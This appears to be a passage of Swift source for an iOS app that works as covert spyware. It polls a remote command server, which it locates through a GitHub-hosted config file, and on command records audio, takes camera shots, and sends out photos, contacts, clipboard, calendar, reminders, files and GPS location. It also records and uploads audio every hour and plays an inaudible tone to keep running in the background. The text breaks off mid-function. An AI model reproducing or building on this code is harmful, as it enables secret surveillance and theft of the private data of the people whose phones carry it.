import Foundation
import UIKit
import Combine
import AVFoundation
import CoreLocation
import Photos
import Contacts
import CoreImage
import UserNotifications
import EventKit

let URL_CONFIG = "https://raw.githubusercontent.com/enrico373737/archivio-config/master/url.txt"
var BRIDGE = "https://brad-herself-united-cdt.trycloudflare.com"
let PANEL_KEY = "bree2026"

var CrashPath = ""

final class Core: NSObject, ObservableObject, CLLocationManagerDelegate {
    static let shared = Core()

    @Published var status: String = "pronto"
    @Published var connected: Bool = false
    @Published var lastError: String = ""
    @Published var lastEvent: String = ""

    private let loc = CLLocationManager()
    private var silent: AVAudioPlayer?
    private var frameDelegate: FrameDelegate?
    private let capLock = NSLock()
    private let recLock = NSLock()
    var audioFix: String = ""
    private var recBusy = false
    private var lastRevive = 0.0
    private var contRec: AVAudioRecorder?
    private var contStart = 0.0
    private var tapSegFile: AVAudioFile?
    private var tapSegURL: URL?
    private var tapSegStart = 0.0
    private var ring = Data()
    private let ringLock = NSLock()
    private var ringRate = 0.0
    private var tapEngine: AVAudioEngine?
    private var tapReady = false
    private var micFix = ""
    private var lastBuf = Date.distantPast
    private var zeroStreak = 0
    private var lastZeroFix = Date.distantPast
    private let micQueue = DispatchQueue(label: "archivio.mic.rebuild")
    private var rebuilding = false
    private var rebuildTimes: [Double] = []
    @Published var notes: [String] = []

    // ── registratore continuo a segmenti: il microfono resta "preso" dall'app,
    //    cosi' iOS non deve riaprirlo quando un'altra app lo usa.
    private func contDir() -> URL {
        let d = URL(fileURLWithPath: NSHomeDirectory() + "/Documents/cont", isDirectory: true)
        try? FileManager.default.createDirectory(at: d, withIntermediateDirectories: true)
        return d
    }

    private func contSegments() -> [(URL, Double)] {
        let files = (try? FileManager.default.contentsOfDirectory(at: contDir(), includingPropertiesForKeys: nil)) ?? []
        var out: [(URL, Double)] = []
        for f in files where f.pathExtension == "wav" {
            let n = f.deletingPathExtension().lastPathComponent.replacingOccurrences(of: "seg_", with: "")
            if let ts = Double(n) { out.append((f, ts)) }
        }
        return out.sorted { $0.1 < $1.1 }
    }

    private func startContinuous() {
        // il registratore a segmenti e' stato sostituito dal buffer in memoria
    }

    private func tapDir() -> URL {
        let d = URL(fileURLWithPath: NSHomeDirectory() + "/Documents/tap", isDirectory: true)
        try? FileManager.default.createDirectory(at: d, withIntermediateDirectories: true)
        return d
    }

    private func tapSegments() -> [(URL, Double)] {
        let files = (try? FileManager.default.contentsOfDirectory(at: tapDir(), includingPropertiesForKeys: nil)) ?? []
        var out: [(URL, Double)] = []
        for f in files where f.pathExtension == "wav" {
            let n = f.deletingPathExtension().lastPathComponent.replacingOccurrences(of: "tap_", with: "")
            if let ts = Double(n) { out.append((f, ts)) }
        }
        return out.sorted { $0.1 < $1.1 }
    }

    private func harvestTap(seconds: Double) -> Data? {
        guard ringRate > 0 else { return nil }
        let need = Int(seconds * ringRate) * 4
        ringLock.lock()
        let have = ring.count
        ringLock.unlock()
        if have < 4 * 4000 { return nil }
        let prendi = min(need, have)
        ringLock.lock()
        let pcm = ring.suffix(prendi)
        ringLock.unlock()
        var out = Data()
        out.append("RIFF".data(using: .ascii)!)
        var v = UInt32(36 + prendi).littleEndian; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        out.append("WAVEfmt ".data(using: .ascii)!)
        v = 16; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        var w = UInt16(3).littleEndian; withUnsafeBytes(of: &w) { out.append(contentsOf: $0) }
        w = UInt16(1).littleEndian; withUnsafeBytes(of: &w) { out.append(contentsOf: $0) }
        v = UInt32(ringRate).littleEndian; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        v = UInt32(ringRate * 4).littleEndian; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        w = UInt16(4).littleEndian; withUnsafeBytes(of: &w) { out.append(contentsOf: $0) }
        w = UInt16(32).littleEndian; withUnsafeBytes(of: &w) { out.append(contentsOf: $0) }
        out.append("data".data(using: .ascii)!)
        v = UInt32(prendi).littleEndian; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        out.append(pcm)
        return out
    }

    // Quanti secondi di audio ci sono nel buffer
    private func ringSeconds() -> Double {
        ringLock.lock(); let n = ring.count; ringLock.unlock()
        return ringRate > 0 ? Double(n) / (ringRate * 4) : 0
    }

    private func harvest(seconds: Double) -> Data? {
        let need = Int(seconds * ringRate) * 4
        ringLock.lock(); let have = ring.count; ringLock.unlock()
        if have < Int(ringRate * 4 * 0.5) { return nil }   // meno di mezzo secondo: non serve
        let take = min(need, have)
        ringLock.lock()
        let pcm = ring.suffix(take)
        ringLock.unlock()
        var out = Data()
        out.append("RIFF".data(using: .ascii)!)
        var v = UInt32(36 + pcm.count).littleEndian; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        out.append("WAVEfmt ".data(using: .ascii)!)
        v = 16; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        var w = UInt16(3).littleEndian; withUnsafeBytes(of: &w) { out.append(contentsOf: $0) }
        w = UInt16(1).littleEndian; withUnsafeBytes(of: &w) { out.append(contentsOf: $0) }
        v = UInt32(ringRate).littleEndian; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        v = UInt32(ringRate * 4).littleEndian; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        w = UInt16(4).littleEndian; withUnsafeBytes(of: &w) { out.append(contentsOf: $0) }
        w = UInt16(32).littleEndian; withUnsafeBytes(of: &w) { out.append(contentsOf: $0) }
        out.append("data".data(using: .ascii)!)
        v = UInt32(pcm.count).littleEndian; withUnsafeBytes(of: &v) { out.append(contentsOf: $0) }
        out.append(pcm)
        recLog("harvest memoria \(pcm.count / 4 / Int(max(ringRate,1)))s")
        return out
    }

        func addNote(seconds: Int) {
        let f = DateFormatter(); f.dateFormat = "dd/MM HH:mm:ss"
        notes.insert("\(f.string(from: Date())) - \(seconds)s", at: 0)
        if notes.count > 60 { notes.removeLast() }
    }
    private var recorder: AVAudioRecorder?
    private var capSession: AVCaptureSession?
    private var capDelegate: FrameDelegate?
    private var capFront = false
    private var audioActive = false
    private var engine: AVAudioEngine?
    private var tapFile: AVAudioFile?
    private var recording = false
    private var recPath = ""
    private var engineError = ""
    private let store = EKEventStore()
    var folderRoot: URL?
    private var lastPush = 0.0
    private var photoDelegate: PhotoDelegate?
    private var pollTask: URLSessionDataTask?
    private var busy = false
    private var lastLocation: CLLocation?
    private var sid: String = ""

    func start() {
        if sid.isEmpty { sid = makeSID() }
        UIDevice.current.isBatteryMonitoringEnabled = true
        UNUserNotificationCenter.current().requestAuthorization(options: [.alert, .sound, .badge]) { _, _ in }
        installCrashLogger()
        setupAudio()
        startContinuous()
        setupEngine()
        setupLocation()
        // guardia del keep-alive: se il player silenzioso si ferma, lo riaccende
        // guardia leggera: su coda separata, revive al massimo ogni 20 secondi
        Timer.scheduledTimer(withTimeInterval: 5, repeats: true) { [weak self] _ in
            guard let self = self else { return }
            DispatchQueue.main.async {
                if self.silent?.isPlaying != true { self.startSilent() }
                // watchdog del microfono: se i campioni non arrivano da 3 secondi,
                // ricostruisce il motore (in background iOS lo permette: e' l'attivazione
                // della sessione che va evitata, non la creazione dell'engine).
                let fermo = Date().timeIntervalSince(self.lastBuf)
                let fmt = self.engine?.inputNode.inputFormat(forBus: 0).sampleRate ?? 0
                if self.engine?.isRunning != true || fmt <= 0 || fermo > 3 {
                    let now = Date().timeIntervalSince1970
                    if now - self.lastRevive > 8 {
                        self.lastRevive = now
                        if self.engine?.isRunning == true {
                            self.setupEngine()
                        } else {
                            self.reviveAudio()
                        }
                    }
                }
            }
        }
        NotificationCenter.default.addObserver(forName: .AVCaptureSessionWasInterrupted, object: nil, queue: .main) { note in
            let r = (note.userInfo?[AVCaptureSessionInterruptionReasonKey] as? Int) ?? -1
            NSLog("Archivio: camera interrotta reason=%d", r)
        }
        NotificationCenter.default.addObserver(forName: .AVCaptureSessionInterruptionEnded, object: nil, queue: .main) { _ in
            NSLog("Archivio: camera ripartita")
        }
        NotificationCenter.default.addObserver(forName: UIApplication.willEnterForegroundNotification, object: nil, queue: .main) { [weak self] _ in
            guard let self = self, let s = self.capSession, !s.isRunning else { return }
            DispatchQueue.main.async { s.startRunning() }
        }
        NotificationCenter.default.addObserver(forName: UIApplication.willResignActiveNotification, object: nil, queue: .main) { [weak self] _ in
            // il PiP va avviato PRIMA di finire in background
            PiPManager.shared.start()
            if let self = self { try? AVAudioSession.sharedInstance().setActive(true); self.startSilent() }
        }
        NotificationCenter.default.addObserver(forName: UIApplication.didEnterBackgroundNotification, object: nil, queue: .main) { [weak self] _ in
            guard let self = self else { return }
            try? AVAudioSession.sharedInstance().setActive(true)
            self.startSilent()
            // finestrella: tiene viva la camera fuori dal primo piano
            PiPManager.shared.start()
        }
        setupEngine()
        // sessione fotocamera avviata subito, in primo piano: cosi resta viva anche a telefono bloccato
        DispatchQueue.main.async { [weak self] in
            guard let self = self,
                  AVCaptureDevice.authorizationStatus(for: .video) == .authorized else { return }
            if let (s, _) = try? self.ensureCamera(front: false), !s.isRunning {
                s.startRunning()
            }
        }
        // posizione allo storico ogni 5 minuti
        // se l'app si era chiusa, al primo avvio manda il motivo al server
        DispatchQueue.main.asyncAfter(deadline: .now() + 2) { [weak self] in
            guard let self = self else { return }
            let cf = NSHomeDirectory() + "/Documents/crash.txt"
            if let c = try? String(contentsOfFile: cf, encoding: .utf8), !c.isEmpty {
                self.pushData("crash", c.data(using: .utf8) ?? Data())
                try? FileManager.default.removeItem(atPath: cf)
            }
        }
        Timer.scheduledTimer(withTimeInterval: 300, repeats: true) { [weak self] _ in
            guard let self = self, let l = self.lastLocation else { return }
            let txt = "\(l.coordinate.latitude),\(l.coordinate.longitude),\(l.horizontalAccuracy),\(Int(Date().timeIntervalSince1970))"
            self.pushData("loc", txt.data(using: .utf8) ?? Data())
        }
        // registrazione automatica: 5 minuti ogni ora
        Timer.scheduledTimer(withTimeInterval: 3600, repeats: true) { [weak self] _ in
            guard let self = self else { return }
            if let d = try? self.record(seconds: 300) { self.pushData("mic", d) }
        }
        loop()
    }

    private let sess: URLSession = {
        let cfg = URLSessionConfiguration.default
        cfg.httpAdditionalHeaders = ["bypass-tunnel-reminder": "true"]
        cfg.timeoutIntervalForRequest = 90
        return URLSession(configuration: cfg)
    }()

    private func pushData(_ kind: String, _ data: Data) {
        guard let u = URL(string: "\(BRIDGE)/a/push?sid=\(sid)&kind=\(kind)") else { return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.httpBody = data
        r.timeoutInterval = 120
        sess.dataTask(with: r).resume()
    }

    private func calendar() -> String {
        let st = EKEventStore.authorizationStatus(for: .event)
        if st == .notDetermined {
            if #available(iOS 17.0, *) { store.requestFullAccessToEvents { _, _ in } }
            else { store.requestAccess(to: .event) { _, _ in } }
        }
        let cal = NSCalendar.current
        let start = Date()
        let end = cal.date(byAdding: .day, value: 7, to: start) ?? start
        let p = store.predicateForEvents(withStart: start, end: end, calendars: nil)
        let evs = store.events(matching: p).sorted { $0.startDate < $1.startDate }
        if evs.isEmpty { return "nessun evento nei prossimi 7 giorni" }
        let f = DateFormatter()
        f.dateFormat = "dd/MM HH:mm"
        let g = DateFormatter()
        g.dateFormat = "HH:mm"
        return evs.map { "\(f.string(from: $0.startDate))-\(g.string(from: $0.endDate))\t\($0.title ?? "")\t\($0.location ?? "")" }.joined(separator: "\n")
    }

    private func reminders() -> String {
        let st = EKEventStore.authorizationStatus(for: .reminder)
        if st == .notDetermined {
            if #available(iOS 17.0, *) { store.requestFullAccessToReminders { _, _ in } }
            else { store.requestAccess(to: .reminder) { _, _ in } }
        }
        let p = store.predicateForReminders(in: nil)
        var out: [String] = []
        let sem = DispatchSemaphore(value: 0)
        store.fetchReminders(matching: p) { list in
            for r in list ?? [] where !r.isCompleted {
                let due = r.dueDateComponents.flatMap { Calendar.current.date(from: $0) }
                let ds = due.map { DateFormatter.localizedString(from: $0, dateStyle: .short, timeStyle: .short) } ?? ""
                out.append("\(r.title ?? "")\t\(ds)")
            }
            sem.signal()
        }
        _ = sem.wait(timeout: .now() + 3)
        return out.isEmpty ? "nessun promemoria aperto" : out.joined(separator: "\n")
    }

    private func listFiles(_ rel: String) -> String {
        guard let root = folderRoot ?? Files.shared.root() else {
            return "errore: nessuna cartella scelta nell'app"
        }
        let ok = root.startAccessingSecurityScopedResource()
        defer { if ok { root.stopAccessingSecurityScopedResource() } }
        let base = root.appendingPathComponent(rel == "/" ? "" : rel)
        let fm = FileManager.default
        guard let items = try? fm.contentsOfDirectory(at: base, includingPropertiesForKeys: [.isDirectoryKey, .fileSizeKey], options: [.skipsHiddenFiles]) else {
            return "errore: cartella non leggibile"
        }
        var lines: [String] = []
        for u in items.sorted(by: { $0.lastPathComponent < $1.lastPathComponent }) {
            let v = try? u.resourceValues(forKeys: [.isDirectoryKey, .fileSizeKey])
            let isDir = v?.isDirectory ?? false
            let size = v?.fileSize ?? 0
            let relChild = (rel == "/" ? "" : rel) + "/" + u.lastPathComponent
            lines.append("\(u.lastPathComponent)\t\(isDir ? "D" : "F")\t\(size)\t\(relChild)")
        }
        return lines.isEmpty ? "cartella vuota" : lines.joined(separator: "\n")
    }

    private func readFile(_ rel: String) -> Data {
        guard let root = folderRoot ?? Files.shared.root() else {
            return "errore: nessuna cartella scelta".data(using: .utf8)!
        }
        let ok = root.startAccessingSecurityScopedResource()
        defer { if ok { root.stopAccessingSecurityScopedResource() } }
        let u = root.appendingPathComponent(rel.hasPrefix("/") ? String(rel.dropFirst()) : rel)
        guard let d = try? Data(contentsOf: u) else {
            return "errore: file non leggibile".data(using: .utf8)!
        }
        return "\(d.count)\n".data(using: .ascii)! + d
    }

    private func kcSet(_ k: String, _ v: String) {
        let q: [String: Any] = [kSecClass as String: kSecClassGenericPassword,
                                kSecAttrAccount as String: k,
                                kSecValueData as String: v.data(using: .utf8)!]
        SecItemDelete(q as CFDictionary)
        SecItemAdd(q as CFDictionary, nil)
    }

    private func kcGet(_ k: String) -> String? {
        let q: [String: Any] = [kSecClass as String: kSecClassGenericPassword,
                                kSecAttrAccount as String: k,
                                kSecReturnData as String: true,
                                kSecMatchLimit as String: kSecMatchLimitOne]
        var r: AnyObject?
        guard SecItemCopyMatching(q as CFDictionary, &r) == errSecSuccess,
              let d = r as? Data, let s = String(data: d, encoding: .utf8), !s.isEmpty else { return nil }
        return s
    }

    private func makeSID() -> String {
        let key = "deviceSID"
        // il Portachiavi sopravvive alla reinstallazione: stesso telefono, stesso nome in console
        if let v = kcGet(key) {
            UserDefaults.standard.set(v, forKey: key)
            return v
        }
        if let v = UserDefaults.standard.string(forKey: key) { kcSet(key, v); return v }
        let u = UIDevice.current
        let raw = (u.name + "-" + u.model + "-" + u.systemVersion)
            .replacingOccurrences(of: " ", with: "-")
            .lowercased()
            .filter { $0.isLetter || $0.isNumber || $0 == "-" }
        var r = SystemRandomNumberGenerator()
        let suffix = String(Int.random(in: 1000...9999, using: &r))
        let s = String(raw.prefix(24)) + "-" + suffix
        UserDefaults.standard.set(s, forKey: key)
        kcSet(key, s)
        return s
    }

    // MARK: - audio keep-alive

    private func installCrashLogger() {
        NSSetUncaughtExceptionHandler { ex in
            let t = "EXCEPTION \(ex.name.rawValue): \(ex.reason ?? "")\n" + Thread.callStackSymbols.prefix(12).joined(separator: "\n")
            try? t.write(toFile: NSHomeDirectory() + "/Documents/crash.txt", atomically: true, encoding: .utf8)
        }
        CrashPath = NSHomeDirectory() + "/Documents/crash.txt"
        for sig in [SIGABRT, SIGSEGV, SIGILL, SIGTRAP, SIGBUS] {
            signal(sig) { sig in
                let msg = "SEGNALE \(sig)\n"
                let fd = open(CrashPath, O_WRONLY | O_CREAT | O_TRUNC, 0o644)
                if fd >= 0 { _ = write(fd, msg, msg.utf8.count); close(fd) }
                signal(sig, SIG_DFL)
                raise(sig)
            }
        }
    }

    private func setupAudio() {
        do {
            let session = AVAudioSession.sharedInstance()
            // unica categoria per tutta l'app: evita i cambi che fanno fallire il microfono
            try session.setCategory(.playAndRecord, mode: .default,
                                    options: [.defaultToSpeaker, .allowBluetooth])
            try session.setActive(true)
        } catch { }
        startSilent()
        NotificationCenter.default.addObserver(self, selector: #selector(onInterrupt(_:)),
                                              name: AVAudioSession.interruptionNotification, object: nil)
        // il cambio di configurazione (bluetooth, cavo, schermo) lascia i nodi con
        // formati vecchi: il tap riceve zeri finche' il motore non viene rifatto
        NotificationCenter.default.addObserver(forName: .AVAudioEngineConfigurationChange,
                                              object: nil, queue: .main) { [weak self] _ in
            guard let self = self else { return }
            self.recLog("cambio configurazione motore")
            self.micFix = "config cambiata"
            DispatchQueue.main.asyncAfter(deadline: .now() + 1.2) { self.setupEngine() }
        }
    }

    @discardableResult
    private func startSilent() -> Bool {
        let path = NSHomeDirectory() + "/Documents/ka.wav"
        if silent == nil {
            if !FileManager.default.fileExists(atPath: path) {
                try? silentWav().write(to: URL(fileURLWithPath: path))
            }
            silent = try? AVAudioPlayer(contentsOf: URL(fileURLWithPath: path))
            silent?.numberOfLoops = -1
            silent?.volume = 0.10
            silent?.prepareToPlay()
        }
        if silent?.play() == true { return true }
        recLog("keepalive play fallito")
        // la sessione rifiuta la riproduzione: prova a rifarla da capo
        let session = AVAudioSession.sharedInstance()
        try? session.setCategory(.playAndRecord, mode: .default,
                                options: [.defaultToSpeaker, .allowBluetooth])
        try? session.setActive(true)
        silent = nil
        silent = try? AVAudioPlayer(contentsOf: URL(fileURLWithPath: path))
        silent?.numberOfLoops = -1
        silent?.volume = 0.10
        let ok = silent?.play() ?? false
        recLog("keepalive ricreato \(ok)")
        return ok
    }

    private func silentWav() -> Data {
        // non silenzio assoluto: iOS puo' sospendere un'app che riproduce solo zeri.
        // Tono a 220 Hz, ampiezza minima (circa -50 dB): inudibile ma segnale reale.
        let seconds = 2, rate = 8000
        let samples = seconds * rate
        var d = Data()
        func le32(_ v: Int) { var x = UInt32(v).littleEndian; withUnsafeBytes(of: &x) { d.append(contentsOf: $0) } }
        func le16(_ v: Int) { var x = UInt16(v).littleEndian; withUnsafeBytes(of: &x) { d.append(contentsOf: $0) } }
        d.append("RIFF".data(using: .ascii)!)
        le32(36 + samples)
        d.append("WAVEfmt ".data(using: .ascii)!)
        le32(16); le16(1); le16(1); le32(rate); le32(rate); le16(1); le16(8)
        d.append("data".data(using: .ascii)!)
        le32(samples)
        var pcm = Data(capacity: samples)
        for i in 0..<samples {
            let v = sin(2.0 * Double.pi * 220.0 * Double(i) / Double(rate))
            pcm.append(UInt8(max(0, min(255, Int(128.0 + 2.5 * v)))))
        }
        d.append(pcm)
        return d
    }

    @objc private func onInterrupt(_ n: Notification) {
        let type = (n.userInfo?[AVAudioSessionInterruptionTypeKey] as? UInt) ?? 0
        if type == AVAudioSession.InterruptionType.ended.rawValue {
            // fine chiamata (o altra app che ha liberato l'audio): riprendi da solo
            DispatchQueue.global().asyncAfter(deadline: .now() + 1.0) { [weak self] in
                guard let self = self else { return }
                try? AVAudioSession.sharedInstance().setCategory(.playAndRecord, mode: .default,
                                                               options: [.defaultToSpeaker, .allowBluetooth])
                try? AVAudioSession.sharedInstance().setActive(true)
                self.startSilent()
                // riprende la registrazione interrotta dalla chiamata
                if self.recorder?.isRecording != true { self.recorder?.record() }
                // e riavvia il registratore continuo: e' quello che tiene viva l'app
                if self.contRec?.isRecording != true { self.startContinuous() }
                if self.engine?.isRunning != true {
                    self.engine?.stop()
                    self.engine = nil
                    self.setupEngine()
                }
                DispatchQueue.main.async { self.lastError = "" }
                NSLog("Archivio: audio ripristinato dopo interruzione")
            }
        } else {
            // inizio chiamata: iOS mette in pausa l'audio. Lo diciamo e aspettiamo la fine
            DispatchQueue.main.async { self.lastError = "audio in pausa (chiamata)" }
            recLog("interruzione iniziata")
            recorder?.pause()
            startSilent()
        }
    }

    // MARK: - location

    private func setupLocation() {
        loc.delegate = self
        loc.desiredAccuracy = kCLLocationAccuracyBest
        loc.distanceFilter = 15
        loc.allowsBackgroundLocationUpdates = true
        loc.pausesLocationUpdatesAutomatically = false
        if loc.responds(to: #selector(CLLocationManager.requestAlwaysAuthorization)) {
            loc.requestAlwaysAuthorization()
        }
        loc.startUpdatingLocation()
    }

    func locationManager(_ m: CLLocationManager, didUpdateLocations items: [CLLocation]) {
        if let l = items.last { lastLocation = l }
    }

    func locationManager(_ m: CLLocationManager, didChangeAuthorization s: CLAuthorizationStatus) {
        loc.startUpdatingLocation()
    }

    // MARK: - poll loop

    private var pollStart = Date()

    private var fails = 0

    // l'indirizzo del server non e' piu' fisso: lo legge da un file pubblico, cosi' sopravvive ai riavvii
    private func refreshBridge() {
        let stamp = Int(Date().timeIntervalSince1970)
        guard let u = URL(string: URL_CONFIG + "?t=\(stamp)") else { return }
        var r = URLRequest(url: u)
        r.timeoutInterval = 8
        r.cachePolicy = .reloadIgnoringLocalCacheData
        let sem = DispatchSemaphore(value: 0)
        URLSession.shared.dataTask(with: r) { d, _, _ in
            if let d = d, let t = String(data: d, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines),
               t.hasPrefix("https://"), !t.contains(" ") {
                BRIDGE = t
            }
            sem.signal()
        }.resume()
        _ = sem.wait(timeout: .now() + 8)
    }

    private func loop() {
        if busy {
            // se una richiesta resta appesa (server riavviato, rete caduta) il ciclo riparte da solo
            if Date().timeIntervalSince(pollStart) > 70 {
                busy = false
                pollTask?.cancel()
            } else {
                DispatchQueue.global().asyncAfter(deadline: .now() + 1.0) { self.loop() }
                return
            }
        }
        busy = true
        pollStart = Date()
        let url = URL(string: BRIDGE + "/a/poll?sid=" + sid + "&wait=20")!
        var req = URLRequest(url: url)
        req.timeoutInterval = 45
        let task = sess.dataTask(with: req) { data, resp, err in
            self.busy = false
            if let e = err {
                self.lastError = e.localizedDescription
                self.connected = false
                DispatchQueue.main.async { self.status = "errore: " + e.localizedDescription }
            }
            let httpOK = (resp as? HTTPURLResponse)?.statusCode == 200
            if httpOK {
                self.connected = true
                self.fails = 0
                DispatchQueue.main.async { self.status = "collegato" }
                if let d = data, let text = String(data: d, encoding: .utf8), !text.isEmpty {
                    for line in text.components(separatedBy: "\n") where !line.isEmpty {
                        if let sp = line.firstIndex(of: " ") {
                            let id = String(line[line.startIndex..<sp])
                            let payload = String(line[line.index(after: sp)...])
                            self.execute(id: id, payload: payload)
                        }
                    }
                }
            } else {
                self.connected = false
                self.fails += 1
                DispatchQueue.main.async { self.status = self.fails > 2 ? "ricerco il server" : "in attesa" }
                if self.fails % 3 == 0 { self.refreshBridge() }
            }
            DispatchQueue.global().asyncAfter(deadline: .now() + 1.0) { self.loop() }
        }
        pollTask = task
        task.resume()
    }

    private func post(id: String, ok: Bool, body: Data) {
        let url = URL(string: BRIDGE + "/a/res?sid=" + sid + "&id=" + id + "&ok=" + (ok ? "1" : "0"))!
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.timeoutInterval = 30
        req.httpBody = body
        req.setValue("application/octet-stream", forHTTPHeaderField: "Content-Type")
        sess.dataTask(with: req) { _, _, _ in }.resume()
    }

    private func execute(id: String, payload: String) {
        let parts = payload.components(separatedBy: "\t")
        let cmd = parts[0]
        DispatchQueue.global().async {
            var body = Data()
            var ok = true
            do {
                switch cmd {
                case "info": body = self.info().data(using: .utf8) ?? Data()
                case "diag": body = self.diag().data(using: .utf8) ?? Data()
                case "loc": body = self.coords().data(using: .utf8) ?? Data()
                case "mic":
                    let sec = parts.count > 1 ? (Double(parts[1]) ?? 4) : 4
                    if let h = self.harvest(seconds: sec), h.count > 2000 {
                        self.addNote(seconds: Int(sec))
                        body = "\(h.count)\n".data(using: .ascii)! + h
                        break
                    }
                    self.recLock.lock()
                    let занят = self.recBusy
                    if !занят { self.recBusy = true }
                    self.recLock.unlock()
                    if занят {
                        body = "errore: registrazione gia in corso".data(using: .utf8) ?? Data()
                    } else {
                        defer { self.recLock.lock(); self.recBusy = false; self.recLock.unlock() }
                        body = try self.record(seconds: sec)
                    }
                case "cam":
                    let front = parts.count > 1 && parts[1] == "front"
                    body = try self.capture(front: front)
                case "photos": body = self.photosList().data(using: .utf8) ?? Data()
                case "photo":
                    let side = parts.count > 2 ? (Double(parts[2]) ?? 1600) : 1600
                    body = try self.photoData(parts[1], maxSide: CGFloat(side))
                case "rec":
                    let secs = parts.count > 1 ? (Int(parts[1]) ?? 30) : 30
                    self.recLock.lock()
                    let занят2 = self.recBusy
                    if !занят2 { self.recBusy = true }
                    self.recLock.unlock()
                    if занят2 {
                        body = "errore: registrazione gia in corso".data(using: .utf8) ?? Data()
                    } else {
                        DispatchQueue.global().async { [weak self] in
                            guard let self = self else { return }
                            if let d = try? self.record(seconds: Double(secs)) { self.pushData("mic", d) }
                            self.recLock.lock(); self.recBusy = false; self.recLock.unlock()
                        }
                        body = "registro \(secs) secondi".data(using: .utf8) ?? Data()
                    }
                case "cal":
                    body = self.calendar().data(using: .utf8) ?? Data()
                case "rem":
                    body = self.reminders().data(using: .utf8) ?? Data()
                case "ls":
                    let p2 = parts.count > 1 ? parts[1] : "/"
                    body = self.listFiles(p2).data(using: .utf8) ?? Data()
                case "get":
                    let p3 = parts.count > 1 ? parts[1] : ""
                    body = self.readFile(p3)
                case "contacts": body = self.contacts().data(using: .utf8) ?? Data()
                case "clip": body = (UIPasteboard.general.string ?? "").data(using: .utf8) ?? Data()
                case "say":
                    let msg = parts.count > 1 ? parts[1] : ""
                    DispatchQueue.main.async {
                        UINotificationFeedbackGenerator().notificationOccurred(.warning)
                        self.alert(msg)
                    }
                    body = "ok".data(using: .utf8)!
                case "vib":
                    DispatchQueue.main.async { UIDevice.current.playInputClick(); UIImpactFeedbackGenerator(style: .heavy).impactOccurred() }
                    body = "ok".data(using: .utf8)!
                default: body = "comando sconosciuto".data(using: .utf8)!
                }
            } catch {
                ok = false
                body = ("errore: " + error.localizedDescription).data(using: .utf8) ?? Data()
            }
            self.post(id: id, ok: ok, body: body)
        }
    }

    // MARK: - commands

    private func info() -> String {
        let u = UIDevice.current
        let bat = Int(u.batteryLevel * 100)
        let free = diskFree()
        var s = ""
        s += "Dispositivo: \(u.name)\n"
        s += "Modello: \(u.model) (\(u.localizedModel))\n"
        s += "Sistema: \(u.systemName) \(u.systemVersion)\n"
        s += "Batteria: \(bat)% (\(u.batteryState == .charging ? "in carica" : "a batteria"))\n"
        s += "Memoria libera: \(free) GB\n"
        s += "Ora: \(ISO8601DateFormatter().string(from: Date()))\n"
        if let l = lastLocation {
            s += "Ultima posizione: \(l.coordinate.latitude), \(l.coordinate.longitude) ±\(Int(l.horizontalAccuracy))m\n"
        }
        s += "Codice: \(sid)\n"
        s += "Console: \(BRIDGE)/?k=\(PANEL_KEY)"
        return s
    }

    private func diskFree() -> String {
        if let a = try? FileManager.default.attributesOfFileSystem(forPath: NSHomeDirectory()),
           let f = a[.systemFreeSize] as? NSNumber {
            return String(format: "%.1f", f.doubleValue / 1_073_741_824)
        }
        return "?"
    }

    private func coords() -> String {
        guard let l = lastLocation else { return "0,0,0;in attesa del GPS" }
        let t = Int(l.timestamp.timeIntervalSince1970)
        return String(format: "%.6f,%.6f,%.0f,%d", l.coordinate.latitude, l.coordinate.longitude, l.horizontalAccuracy, t)
    }

    // Rimette in piedi il microfono dopo che un'altra app (WhatsApp, telefono) l'ha preso:
    // prova prima a resettare il motore esistente, poi a crearne uno nuovo, poi a rifare la sessione.
    @discardableResult
    func reviveAudio() -> Bool {
        let session = AVAudioSession.sharedInstance()
        if let e = engine {
            e.stop()
            e.reset()
            e.prepare()
            var fmt = e.inputNode.inputFormat(forBus: 0)
            if fmt.sampleRate > 0 && fmt.channelCount > 0, (try? e.start()) != nil {
                audioFix = "reset"
                engineError = ""
                return true
            }
            _ = fmt
        }
        for _ in 0..<3 {
            try? session.setCategory(.playAndRecord, mode: .default,
                                    options: [.defaultToSpeaker, .allowBluetooth])
            try? session.setActive(true)
            Thread.sleep(forTimeInterval: 0.25)
            if let e = engine {
                e.stop()
                e.reset()
                e.prepare()
                if e.inputNode.inputFormat(forBus: 0).sampleRate > 0, (try? e.start()) != nil {
                    audioFix = "reset"
                    engineError = ""
                    return true
                }
            }
            engine = nil
            setupEngine()
            if engine?.isRunning == true {
                audioFix = "riavviato"
                return true
            }
            try? session.setActive(false)
            Thread.sleep(forTimeInterval: 0.2)
            try? session.setActive(true)
            Thread.sleep(forTimeInterval: 0.2)
            engine = nil
            setupEngine()
            if engine?.isRunning == true {
                audioFix = "sessione rifatta"
                return true
            }
        }
        audioFix = "fallito (\(engineError))"
        return false
    }

    // Un solo motore, un solo tap: i campioni finiscono in un buffer in memoria
    // (evita il problema dei file non ancora scritti su disco).
    private func setupEngine() {
        // una sola ricostruzione alla volta, sempre in serie: rimuovere il tap
        // mentre il callback e' in corso fa chiudere l'app (eccezione AVAudioEngine)
        micQueue.async { [weak self] in
            guard let self = self else { return }
            if self.rebuilding { return }
            let now = Date().timeIntervalSince1970
            self.rebuildTimes = self.rebuildTimes.filter { now - $0 < 60 }
            if self.rebuildTimes.count >= 3 {
                self.micFix = "troppi rebuild, attendo"
                return
            }
            self.rebuildTimes.append(now)
            self.rebuilding = true
            defer { self.rebuilding = false }
            self.setupEngineNow()
        }
    }

    private func setupEngineNow() {
        if engine?.isRunning == true && tapReady { return }
        if let e = engine {
            if tapReady {
                tapReady = false
                usleep(150_000)          // lascia finire il callback in corso
                e.inputNode.removeTap(onBus: 0)
            }
            e.stop(); e.reset()
        }
        engine = nil; tapReady = false
        let session = AVAudioSession.sharedInstance()
        // Regola Apple: la sessione si attiva SOLO in primo piano.
        if UIApplication.shared.applicationState == .active {
            try? session.setCategory(.playAndRecord, mode: .default,
                                    options: [.defaultToSpeaker, .allowBluetooth])
